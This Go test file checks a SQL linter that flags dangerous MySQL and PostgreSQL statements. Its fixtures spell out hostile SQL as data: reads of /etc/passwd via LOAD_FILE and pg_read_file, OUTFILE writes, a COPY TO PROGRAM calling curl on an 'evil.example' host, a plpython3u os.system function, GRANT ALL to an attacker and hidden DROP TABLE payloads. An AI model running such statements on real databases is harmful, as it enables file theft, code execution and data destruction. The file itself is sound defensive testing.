package sqllint

import (
	"errors"
	"fmt"
	"strings"
	"testing"
)

func hasRule(res Result, code string) bool {
	for _, f := range res.Findings {
		if f.RuleCode == code {
			return true
		}
	}
	return false
}

func TestLint_InputBoundsAndValidation(t *testing.T) {
	if _, err := Lint("oracle", "SELECT 1"); !errors.Is(err, ErrInvalidInput) {
		t.Fatalf("bad engine err = %v, want ErrInvalidInput", err)
	}
	if _, err := Lint("mysql", "   \n\t  "); !errors.Is(err, ErrInvalidInput) {
		t.Fatalf("empty sql err = %v, want ErrInvalidInput", err)
	}
	if _, err := Lint("mysql", "SELECT 1\x00"); !errors.Is(err, ErrInvalidInput) {
		t.Fatalf("nul byte err = %v, want ErrInvalidInput", err)
	}
	if _, err := Lint("mysql", strings.Repeat("A", MaxSQLPrecheckBytes+1)); !errors.Is(err, ErrInvalidInput) {
		t.Fatalf("oversize sql err = %v, want ErrInvalidInput", err)
	}
	var many strings.Builder
	for i := 0; i < MaxSQLPrecheckStatements+1; i++ {
		many.WriteString("SELECT 1;")
	}
	if _, err := Lint("mysql", many.String()); !errors.Is(err, ErrInvalidInput) {
		t.Fatalf("too many statements err = %v, want ErrInvalidInput", err)
	}
	if _, err := Lint("mysql", "-- only a comment"); !errors.Is(err, ErrInvalidInput) {
		t.Fatalf("comment-only sql err = %v, want ErrInvalidInput", err)
	}
}

func TestLint_MySQLRuleCatalogAndTautologyAccuracy(t *testing.T) {
	tests := []struct {
		name           string
		sql            string
		wantRisk       string
		wantCritical   bool
		wantRules      []string
		forbidRules    []string
		wantCandidate  string
		wantTableCount int
	}{
		{
			name:         "RCE LOAD DATA INFILE",
			sql:          "LOAD DATA LOCAL INFILE '/etc/passwd' INTO TABLE users",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleRCEFileExfil},
		},
		{
			name:         "RCE SELECT INTO OUTFILE",
			sql:          "SELECT * FROM users INTO OUTFILE '/tmp/pwn.txt'",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleRCEFileExfil},
		},
		{
			name:         "RCE LOAD_FILE",
			sql:          "SELECT LOAD_FILE('/etc/passwd') LIMIT 1",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleRCEFileExfil},
		},
		{
			name:         "RCE INSTALL PLUGIN fallback",
			sql:          "INSTALL PLUGIN evil SONAME 'evil.so'",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleRCEFileExfil, RuleSQLParseError},
		},
		{
			name:         "PRIVILEGE_ESCALATION GRANT",
			sql:          "GRANT ALL PRIVILEGES ON *.* TO 'attacker'@'%'",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RulePrivilegeEscalation},
		},
		{
			name:         "PRIVILEGE_ESCALATION SET GLOBAL",
			sql:          "SET GLOBAL max_connections = 9999",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RulePrivilegeEscalation},
		},
		{
			name:         "DESTRUCTIVE_DROP_DATABASE",
			sql:          "DROP DATABASE orders_prod",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleDestructiveDropDatabase},
		},
		{
			name:           "DESTRUCTIVE_DROP_OR_TRUNCATE DROP TABLE",
			sql:            "DROP TABLE orders",
			wantRisk:       SeverityCritical,
			wantCritical:   true,
			wantRules:      []string{RuleDestructiveDropOrTruncate},
			wantTableCount: 1,
		},
		{
			name:           "DESTRUCTIVE_DROP_OR_TRUNCATE TRUNCATE",
			sql:            "TRUNCATE TABLE audit_logs",
			wantRisk:       SeverityCritical,
			wantCritical:   true,
			wantRules:      []string{RuleDestructiveDropOrTruncate},
			wantTableCount: 1,
		},
		{
			name:           "DESTRUCTIVE_DROP_OR_TRUNCATE DROP PARTITION",
			sql:            "ALTER TABLE events DROP PARTITION p2025",
			wantRisk:       SeverityCritical,
			wantCritical:   true,
			wantRules:      []string{RuleDestructiveDropOrTruncate},
			wantTableCount: 1,
		},
		{
			name:         "DML_MISSING_WHERE UPDATE",
			sql:          "UPDATE orders SET status = 'cancelled'",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleDMLMissingWhere},
		},
		{
			name:         "DML_MISSING_WHERE DELETE",
			sql:          "DELETE FROM sessions",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleDMLMissingWhere},
		},
		{
			name:         "DML_TAUTOLOGY_WHERE 1=1",
			sql:          "UPDATE orders SET status = 'archived' WHERE 1 = 1",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleDMLTautologyWhere},
		},
		{
			name:         "DML_TAUTOLOGY_WHERE OR 1=1",
			sql:          "DELETE FROM orders WHERE status = 'x' OR 1 = 1",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleDMLTautologyWhere},
		},
		{
			name:         "DML_TAUTOLOGY_WHERE string equality and arithmetic",
			sql:          "DELETE FROM orders WHERE status = 'x' OR (2 - 1 = 1)",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleDMLTautologyWhere},
		},
		{
			name:         "DML_TAUTOLOGY_WHERE self column",
			sql:          "UPDATE orders SET status = 'x' WHERE id = id",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleDMLTautologyWhere},
		},
		{
			name:          "NON-false-positive AND 1=1 with LIMIT",
			sql:           "UPDATE orders SET status = 'done' WHERE status = 'active' AND 1 = 1 LIMIT 500",
			wantRisk:      SeverityLow,
			wantCritical:  false,
			forbidRules:   []string{RuleDMLTautologyWhere, RuleDMLMissingWhere, RuleDMLUnboundedBatch},
			wantCandidate: "select 1 from orders where `status` = 'active' and 1 = 1",
		},
		{
			name:          "Filtered DELETE without LIMIT -> medium unbounded batch + candidate",
			sql:           "DELETE FROM orders WHERE created_at < '2025-01-01'",
			wantRisk:      SeverityMedium,
			wantCritical:  false,
			wantRules:     []string{RuleDMLUnboundedBatch},
			forbidRules:   []string{RuleDMLMissingWhere, RuleDMLTautologyWhere},
			wantCandidate: "select 1 from orders where created_at < '2025-01-01'",
		},
		{
			name:         "DDL_LOCK_RISK ADD INDEX missing algorithm/lock",
			sql:          "ALTER TABLE orders ADD INDEX idx_status (status)",
			wantRisk:     SeverityHigh,
			wantCritical: false,
			wantRules:    []string{RuleDDLLockRisk},
		},
		{
			name:         "Safe online ADD INDEX with ALGORITHM=INPLACE LOCK=NONE",
			sql:          "ALTER TABLE orders ADD INDEX idx_status (status), ALGORITHM=INPLACE, LOCK=NONE",
			wantRisk:     SeverityLow,
			wantCritical: false,
			forbidRules:  []string{RuleDDLLockRisk},
		},
		{
			name:         "DDL_LOCK_RISK + DDL_DROP_COLUMN_OR_INDEX on DROP COLUMN",
			sql:          "ALTER TABLE orders DROP COLUMN legacy_note",
			wantRisk:     SeverityHigh,
			wantCritical: false,
			wantRules:    []string{RuleDDLLockRisk, RuleDDLDropColumnOrIndex},
		},
		{
			name:         "MYSQL_EXECUTABLE_COMMENT unpacking hidden DROP TABLE",
			sql:          "SELECT 1 /*!50000 ; DROP TABLE users */",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleMySQLExecutableComment, RuleDestructiveDropOrTruncate},
		},
		{
			name:         "DYNAMIC_SQL_OR_DO_BLOCK CALL",
			sql:          "CALL migrate_orders()",
			wantRisk:     SeverityHigh,
			wantCritical: false,
			wantRules:    []string{RuleDynamicSQLOrDoBlock},
		},
		{
			name:         "DYNAMIC_SQL_OR_DO_BLOCK PREPARE",
			sql:          "PREPARE s FROM 'DROP TABLE users'",
			wantRisk:     SeverityHigh,
			wantCritical: false,
			wantRules:    []string{RuleDynamicSQLOrDoBlock},
		},
		{
			name:         "SQL_PARSE_ERROR fail-closed on broken SQL",
			sql:          "UPDAT orders SET a = ",
			wantRisk:     SeverityHigh,
			wantCritical: false,
			wantRules:    []string{RuleSQLParseError},
		},
		{
			name:         "MULTI_STATEMENT_DDL_DML_MIX",
			sql:          "ALTER TABLE orders ADD COLUMN tag VARCHAR(32); UPDATE orders SET tag = 'v1' WHERE id = 1 LIMIT 10;",
			wantRisk:     SeverityHigh,
			wantCritical: false,
			wantRules:    []string{RuleMultiStatementDDLDMLMix},
		},
		{
			name:         "SELECT_STAR_OR_MISSING_LIMIT",
			sql:          "SELECT * FROM orders",
			wantRisk:     SeverityLow,
			wantCritical: false,
			wantRules:    []string{RuleSelectStarOrMissingLimit},
		},
		{
			name:         "Clean bounded SELECT",
			sql:          "SELECT id, status FROM orders WHERE id = 42 LIMIT 10",
			wantRisk:     SeverityLow,
			wantCritical: false,
			forbidRules:  []string{RuleSelectStarOrMissingLimit},
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			res, err := Lint(EngineMySQL, tc.sql)
			if err != nil {
				t.Fatalf("Lint(%q) unexpected error: %v", tc.sql, err)
			}
			if res.RiskLevel != tc.wantRisk {
				t.Errorf("riskLevel = %q, want %q (findings=%+v)", res.RiskLevel, tc.wantRisk, res.Findings)
			}
			if res.HasCriticalFindings != tc.wantCritical {
				t.Errorf("hasCriticalFindings = %v, want %v", res.HasCriticalFindings, tc.wantCritical)
			}
			for _, want := range tc.wantRules {
				if !hasRule(res, want) {
					t.Errorf("missing expected rule %q in %+v", want, res.Findings)
				}
			}
			for _, forbid := range tc.forbidRules {
				if hasRule(res, forbid) {
					t.Errorf("unexpected forbidden rule %q in %+v", forbid, res.Findings)
				}
			}
			if tc.wantCandidate != "" {
				if len(res.Statements) == 0 || strings.ToLower(strings.TrimSpace(res.Statements[0].Candidate.SynthesizedSelectSQL)) != tc.wantCandidate {
					got := ""
					if len(res.Statements) > 0 {
						got = res.Statements[0].Candidate.SynthesizedSelectSQL
					}
					t.Errorf("synthesized candidate = %q, want %q", got, tc.wantCandidate)
				}
			}
			if tc.wantTableCount > 0 && len(res.ReferencedTables) != tc.wantTableCount {
				t.Errorf("referencedTables = %+v, want count %d", res.ReferencedTables, tc.wantTableCount)
			}
		})
	}
}

func TestLint_PostgreSQLRuleCatalogDollarQuotesAndCandidates(t *testing.T) {
	tests := []struct {
		name         string
		sql          string
		wantRisk     string
		wantCritical bool
		wantRules    []string
		forbidRules  []string
		wantStmts    int
	}{
		{
			name:         "COPY PROGRAM RCE",
			sql:          "COPY orders TO PROGRAM 'curl http://evil.example'",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleRCEFileExfil},
		},
		{
			name:         "COPY TO server file path",
			sql:          "COPY orders TO '/tmp/dump.csv'",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleRCEFileExfil},
		},
		{
			name:         "pg_read_file RCE",
			sql:          "SELECT pg_read_file('/etc/passwd') LIMIT 1",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleRCEFileExfil},
		},
		{
			name:         "Untrusted plpythonu + SECURITY DEFINER + dollar-quote with semicolons",
			sql:          "CREATE FUNCTION pwn() RETURNS void LANGUAGE plpython3u SECURITY DEFINER AS $body$ import os; os.system('id'); $body$;",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleRCEFileExfil, RulePrivilegeEscalation},
			wantStmts:    1,
		},
		{
			name:         "CREATE EXTENSION",
			sql:          "CREATE EXTENSION IF NOT EXISTS dblink",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleRCEFileExfil},
		},
		{
			name:         "ALTER SYSTEM privilege escalation",
			sql:          "ALTER SYSTEM SET log_statement = 'none'",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RulePrivilegeEscalation},
		},
		{
			name:         "SET ROLE privilege escalation",
			sql:          "SET ROLE postgres",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RulePrivilegeEscalation},
		},
		{
			name:         "DROP SCHEMA CASCADE",
			sql:          "DROP SCHEMA billing CASCADE",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleDestructiveDropDatabase},
		},
		{
			name:         "CREATE INDEX without CONCURRENTLY",
			sql:          "CREATE INDEX idx_orders_status ON public.orders (status)",
			wantRisk:     SeverityHigh,
			wantCritical: false,
			wantRules:    []string{RuleDDLLockRisk},
		},
		{
			name:         "CREATE INDEX CONCURRENTLY clean",
			sql:          "CREATE INDEX CONCURRENTLY idx_orders_status ON public.orders (status)",
			wantRisk:     SeverityLow,
			wantCritical: false,
			forbidRules:  []string{RuleDDLLockRisk},
		},
		{
			name:         "ADD FOREIGN KEY without NOT VALID",
			sql:          "ALTER TABLE orders ADD CONSTRAINT fk_cust FOREIGN KEY (customer_id) REFERENCES customers(id)",
			wantRisk:     SeverityHigh,
			wantCritical: false,
			wantRules:    []string{RuleDDLLockRisk},
		},
		{
			name:         "ADD FOREIGN KEY with NOT VALID clean",
			sql:          "ALTER TABLE orders ADD CONSTRAINT fk_cust FOREIGN KEY (customer_id) REFERENCES customers(id) NOT VALID",
			wantRisk:     SeverityLow,
			wantCritical: false,
			forbidRules:  []string{RuleDDLLockRisk},
		},
		{
			name:         "VACUUM FULL lock risk",
			sql:          "VACUUM FULL orders",
			wantRisk:     SeverityHigh,
			wantCritical: false,
			wantRules:    []string{RuleDDLLockRisk},
		},
		{
			name:         "DO dollar-quoted anonymous block",
			sql:          "DO $$ BEGIN PERFORM 1; PERFORM 2; END $$;",
			wantRisk:     SeverityHigh,
			wantCritical: false,
			wantRules:    []string{RuleDynamicSQLOrDoBlock},
			wantStmts:    1,
		},
		{
			name:         "PG tautology OR TRUE",
			sql:          "DELETE FROM orders WHERE status = 'x' OR TRUE",
			wantRisk:     SeverityCritical,
			wantCritical: true,
			wantRules:    []string{RuleDMLTautologyWhere},
		},
		{
			name:         "PG non-false-positive AND 1=1",
			sql:          "UPDATE public.orders o SET status = 'done' WHERE o.status = 'active' AND 1 = 1",
			wantRisk:     SeverityLow,
			wantCritical: false,
			forbidRules:  []string{RuleDMLTautologyWhere, RuleDMLMissingWhere},
		},
		{
			name:         "Nested PG block comment with semicolon inside",
			sql:          "/* outer /* inner ; DROP TABLE x; */ comment */ SELECT id FROM orders LIMIT 5",
			wantRisk:     SeverityLow,
			wantCritical: false,
			forbidRules:  []string{RuleDestructiveDropOrTruncate, RuleSQLParseError},
			wantStmts:    1,
		},
	}

	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			res, err := Lint(EnginePostgreSQL, tc.sql)
			if err != nil {
				t.Fatalf("Lint(pg, %q) err: %v", tc.sql, err)
			}
			if res.RiskLevel != tc.wantRisk {
				t.Errorf("riskLevel = %q, want %q (findings=%+v)", res.RiskLevel, tc.wantRisk, res.Findings)
			}
			if res.HasCriticalFindings != tc.wantCritical {
				t.Errorf("hasCriticalFindings = %v, want %v", res.HasCriticalFindings, tc.wantCritical)
			}
			if tc.wantStmts > 0 && res.StatementCount != tc.wantStmts {
				t.Errorf("statementCount = %d, want %d", res.StatementCount, tc.wantStmts)
			}
			for _, want := range tc.wantRules {
				if !hasRule(res, want) {
					t.Errorf("missing expected rule %q in %+v", want, res.Findings)
				}
			}
			for _, forbid := range tc.forbidRules {
				if hasRule(res, forbid) {
					t.Errorf("unexpected forbidden rule %q in %+v", forbid, res.Findings)
				}
			}
		})
	}

	// Verify PG filtered UPDATE synthesizes a valid deparsed SELECT 1 candidate.
	res, err := Lint(EnginePostgreSQL, "UPDATE public.orders AS o SET status = 'done' WHERE o.customer_id = 42")
	if err != nil {
		t.Fatalf("Lint PG update: %v", err)
	}
	if len(res.Statements) != 1 || res.Statements[0].Candidate.SynthesizedSelectSQL == "" {
		t.Fatalf("expected PG synthesized SELECT candidate, got %+v", res.Statements)
	}
	if !strings.HasPrefix(strings.ToUpper(res.Statements[0].Candidate.SynthesizedSelectSQL), "SELECT 1 FROM") {
		t.Fatalf("unexpected PG candidate SQL: %q", res.Statements[0].Candidate.SynthesizedSelectSQL)
	}

	// Unclosed string literal with hidden DROP TABLE must fail closed with critical finding + SQL_PARSE_ERROR.
	unclosed, err := Lint(EngineMySQL, "DROP TABLE users; SELECT 'unclosed")
	if err != nil {
		t.Fatalf("Lint unclosed: %v", err)
	}
	if !unclosed.HasCriticalFindings || !hasRule(unclosed, RuleDestructiveDropOrTruncate) || !hasRule(unclosed, RuleSQLParseError) {
		t.Fatalf("expected critical + parse error on unclosed payload, got %+v", unclosed.Findings)
	}

	// System schemas must be excluded from ReferencedTables.
	sysRes, err := Lint(EngineMySQL, "SELECT table_name FROM information_schema.tables LIMIT 5")
	if err != nil {
		t.Fatalf("Lint info_schema: %v", err)
	}
	if len(sysRes.ReferencedTables) != 0 {
		t.Fatalf("expected system table filtered out, got %+v", sysRes.ReferencedTables)
	}

	// Additional PG DDL lock rules: CLUSTER, REINDEX, DROP INDEX without CONCURRENTLY, ALTER COLUMN TYPE.
	for _, q := range []string{
		"CLUSTER orders USING orders_pkey",
		"REINDEX TABLE orders",
		"DROP INDEX idx_orders_status",
		"ALTER TABLE orders ALTER COLUMN amount TYPE numeric(18,2)",
	} {
		r, rErr := Lint(EnginePostgreSQL, q)
		if rErr != nil || !hasRule(r, RuleDDLLockRisk) {
			t.Fatalf("expected DDL_LOCK_RISK for %q, got err=%v findings=%+v", q, rErr, r.Findings)
		}
	}
	for _, q := range []string{
		"REINDEX TABLE CONCURRENTLY orders",
		"DROP INDEX CONCURRENTLY idx_orders_status",
	} {
		r, rErr := Lint(EnginePostgreSQL, q)
		if rErr != nil || hasRule(r, RuleDDLLockRisk) {
			t.Fatalf("did not expect DDL_LOCK_RISK for %q, got err=%v findings=%+v", q, rErr, r.Findings)
		}
	}
}

func TestFinalizeFindings_TruncationPreservesCritical(t *testing.T) {
	raw := make([]Finding, 0, MaxSQLPrecheckFindings+10)
	for i := 1; i <= MaxSQLPrecheckFindings+5; i++ {
		raw = append(raw, Finding{
			RuleCode:       RuleSelectStarOrMissingLimit,
			Severity:       SeverityLow,
			Category:       CategoryPerformance,
			StatementIndex: i,
			Message:        fmt.Sprintf("low finding %d", i),
		})
	}
	raw = append(raw, Finding{
		RuleCode:       RuleDestructiveDropDatabase,
		Severity:       SeverityCritical,
		Category:       CategoryDestructive,
		StatementIndex: 99,
		Message:        "critical finding at tail",
	})

	findings, risk, hasCrit, truncated := FinalizeFindings(raw)
	if !truncated {
		t.Fatal("expected findingsTruncated = true")
	}
	if len(findings) != MaxSQLPrecheckFindings {
		t.Fatalf("len(findings) = %d, want %d", len(findings), MaxSQLPrecheckFindings)
	}
	if risk != SeverityCritical || !hasCrit {
		t.Fatalf("risk=%q hasCrit=%v, want critical/true", risk, hasCrit)
	}
	if findings[0].RuleCode != RuleDestructiveDropDatabase {
		t.Fatalf("expected critical finding sorted first, got %+v", findings[0])
	}
}
